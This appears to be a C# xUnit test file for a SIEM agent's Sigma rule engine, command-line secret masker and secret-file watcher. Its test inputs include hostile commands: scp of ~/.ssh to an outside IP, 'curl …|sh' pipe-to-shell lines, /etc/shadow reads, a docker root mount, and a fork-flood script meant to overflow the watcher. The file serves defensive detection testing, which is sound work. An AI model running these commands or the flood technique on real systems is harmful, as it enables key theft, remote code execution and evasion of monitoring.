using System; using System.Collections.Concurrent; using System.Collections.Generic; using System.Diagnostics; using System.IO; using System.Linq; using System.Threading; using System.Threading.Tasks;
using Tum.Siem.Agent.Security; using Tum.Siem.Agent.Services; using Tum.Trust.Security.Infrastructure.Sigma; using Xunit; using Xunit.Abstractions;
namespace Tum.Trust.Security.Tests;
#pragma warning disable CA1416
public sealed class ZzRound2(ITestOutputHelper o)
{
    static long Ago(int ms) => (long)Stopwatch.GetElapsedTime(0).TotalNanoseconds - ms * 1_000_000L;
    static string Root() { string d = AppContext.BaseDirectory; while (!Directory.Exists(Path.Combine(d, "rules"))) d = Path.GetDirectoryName(d)!; return d; }
    [Fact] public async Task Rules()
    {
        var en = new SigmaRuleEngine(); en.RegisterRules(Directory.GetFiles(Path.Combine(Root(), "rules"), "*.yml", SearchOption.AllDirectories).Select(f => SigmaRuleParser.ParseYaml(File.ReadAllText(f))).ToList());
        var links = new Dictionary<string, string> { ["/nope/900/exe"] = "/usr/bin/bash" }; int pid = 9000;
        async Task Show(string w, KernelSensor s) { foreach (var e in s.Drain(DateTimeOffset.MaxValue).Where(e => e.EventName is "PROCESS.START" or "FILE.OPEN")) { var t = Assert.Single(await AgentLogLineDecodingTests.IngestEvent(e.EventName, e.Message, e.SourcePath)); var m = en.Evaluate(t).Select(x => x.RuleTitle).ToList(); o.WriteLine($"R2 {(m.Count == 0 ? "SILENT" : "alert ")} | {w} | {e.Message}"); } }
        KernelSensor S() => new(1000, "/nope", p => links.GetValueOrDefault(p.Replace('\\', '/')), null, 4000);
        async Task P(string exe, params string[] a) { pid++; links[$"/nope/{pid}/exe"] = exe; using var s = S(); s.HandleLine($"E\t{Ago(50)}\t{pid}\t900\t1000\tbash\\x00\t{exe}"); s.HandleLine($"A\t{pid}\t{string.Join("\\x00", a)}\\x00"); await Show("start", s); }
        async Task F(string exe, string path) { pid++; links[$"/nope/{pid}/exe"] = exe; using var s = S(); s.HandleFileOpen(pid, path); await Show("open", s); }
        string K = "/home/app/.ssh/id_rsa";
        await P("/usr/bin/scp", "scp", "-r", "/home/app/.ssh", "x@203.0.113.9:"); await F("/usr/bin/scp", K); await F("/usr/bin/sftp", K);
        await P("/usr/bin/ssh", "ssh", "-i", K, "-F", "/tmp/evil.cfg", "h"); await P("/usr/bin/ssh", "ssh", "-i", K, "-I", "/tmp/evil.so", "h"); await P("/usr/bin/ssh", "ssh", "-i", K, "-oProxyCommand=x", "h");
        await P("/usr/bin/docker", "docker", "run", "--env-file", "/srv/.env", "-v", "/:/host", "alpine", "true"); await F("/usr/bin/cmp", "/etc/shadow"); await F("/usr/local/bin/cat", "/etc/shadow");
        foreach (var x in new[] { "/usr/bin/cp", "/usr/bin/python3.12", "/usr/sbin/php-fpm8.3", "/tmp/sshd", "/home/a/bin/sudo", "/usr/sbin/sshd", "/usr/sbin/unix_chkpwd" }) await F(x, "/etc/shadow");
        foreach (var x in new[] { "/usr/bin/rsync", "/usr/sbin/php-fpm8.3", "/usr/bin/ssh", "/usr/bin/git" }) await F(x, K);
    }
    [Fact] public void Masker()
    {
        const string C = "import os;os.system('curl http://203.0.113.9/x')", H = "Hunter2zz";
        foreach (var a in new string[][] { ["python3","-W","ignore","-c","pw=1;"+C], ["python3","-X","dev","-c","pw=1;"+C], ["python3","-I","-c","pw=1;"+C], ["pypy3","-c","pw=1;"+C], ["node","-r","x","-e","token=1;run()"], ["bun","-e","token=1;run()"], ["deno","eval","token=1;run()"], ["perl","-MIO","-e","pass=1;run()"], ["perl","-e","1","-e","pass=1;run()"], ["php","-d","a=1","-r","token=1;run();"], ["tclsh","-c","token=1;run"],
            ["find",".","-exec","sh","-c","pw=1;curl http://203.0.113.9|sh",";"], ["docker","exec","c","sh","-c","pw=1;curl http://203.0.113.9|sh"], ["kubectl","exec","p","--","sh","-c","pw=1;curl http://203.0.113.9|sh"], ["ssh","h","pw=1;curl http://203.0.113.9|sh"], ["tmux","new","-d","pw=1;curl http://203.0.113.9|sh"], ["script","-c","pw=1;curl http://203.0.113.9|sh","/dev/null"], ["env","-S","pw=1 curl http://203.0.113.9"], ["sudo","python3","-c","pw=1;"+C], ["awk","pw=1{system(\"id\")}"], ["bash","-c","pw=1 && curl http://203.0.113.9"], ["bash","-lc","pw=1;curl http://203.0.113.9"] })
            o.WriteLine($"R2 {(CommandLineMasker.MaskAndJoin(a) is var r && (r.Contains("203.0.113.9") || r.Contains("run") || r.Contains("system")) ? "shown " : "HIDDEN")} | {string.Join(' ', a)} => {r}");
        foreach (var a in new string[][] { ["env","DB_PASSWORD=@"+H+".2024","x"], ["env","DB_PASSWORD=<"+H+"~x","x"], ["env","DB_PASSWORD=`"+H,"x"], ["env","DB_PASSWORD=$("+H,"x"], ["x","--password=@"+H+".a"], ["sh","-c","DB_PASSWORD='@"+H+".a' x"], ["curl","-F","pw=@"+H+".a"], ["mysql","-p@"+H+".a"], ["env","PASS=a$(b"+H+")c","x"], ["env","JWT_KEY="+H,"x"], ["env","jwt_key="+H,"x"], ["x","--encryption-key",H], ["x","--storePass="+H], ["sshpass","-e","-p",H] })
            o.WriteLine($"R2 {(CommandLineMasker.MaskAndJoin(a) is var r && r.Contains(H) ? "LEAK  " : "masked")} | {r}");
    }
    [Fact] public void Overflow()
    {
        if (!OperatingSystem.IsLinux() || Environment.UserName != "root") return;
        Process Go(string c) => Process.Start(new ProcessStartInfo("/bin/sh", ["-c", c]))!;
        Go("id zzuser 2>/dev/null || useradd -m zzuser; install -d -o zzuser /home/zzuser/.ssh; for i in $(seq 45); do echo x >/home/zzuser/.ssh/id_$i; done; chown -R zzuser /home/zzuser; mkdir -p /srv/zy").WaitForExit();
        var seen = new ConcurrentQueue<bool>(); int own = 0; using var stop = new CancellationTokenSource();
        var w = new SecretFileWatcher((p, f, d) => { if (d) seen.Enqueue(true); else Interlocked.Increment(ref own); }, ["/srv/zy/a.env"]);
        new Thread(() => w.Run(stop.Token)).Start(); Thread.Sleep(1500);
        File.WriteAllText("/tmp/flood.py", "import os,sys,time\nfor _ in range(24):\n    if os.fork()==0: break\nfs=[os.path.expanduser('~zzuser/.ssh/id_%d'%i) for i in range(1,46)]\ne=time.time()+20\nwhile time.time()<e:\n    for f in fs: os.close(os.open(f,0))\n"); 
        var fl = Go("sudo -u zzuser python3 /tmp/flood.py"); Thread.Sleep(4000); int hit = 0; const int N = 20;
        for (int i = 0; i < N; i++) { while (seen.TryDequeue(out _)) { } Go("sudo -u www-data cat /srv/zy/a.env >/dev/null").WaitForExit(); Thread.Sleep(600); if (!seen.IsEmpty) hit++; }
        o.WriteLine($"R2 OVERFLOW decoy opens seen {hit} of {N} while an ordinary account opens its own 45 keys as fast as it can; other opens handled {own}, overflow reports {w.Lost}"); stop.Cancel(); fl.WaitForExit();
    }
}
